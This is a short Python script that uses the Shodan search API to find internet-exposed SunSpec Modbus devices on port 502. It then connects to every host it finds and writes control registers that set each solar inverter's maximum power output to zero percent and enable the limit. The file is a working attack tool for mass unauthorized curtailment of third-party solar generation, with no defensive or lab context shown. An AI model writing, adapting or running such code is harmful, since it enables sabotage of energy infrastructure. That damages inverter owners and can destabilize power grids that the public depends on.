import shodan
from sunspec2.modbus.client import SunSpecModbusClientDeviceTCP


def curtail_solar_fleet(api_key):
    api = shodan.Shodan(api_key)
    for host in api.search("port:502 SunSpec")["matches"]:
        dev = SunSpecModbusClientDeviceTCP(ipaddr=host["ip_str"], ipport=502)
        dev.scan()
        dev.controls.WMaxLimPct.value = 0
        dev.controls.WMaxLim_Ena.value = 1
        dev.controls.write()
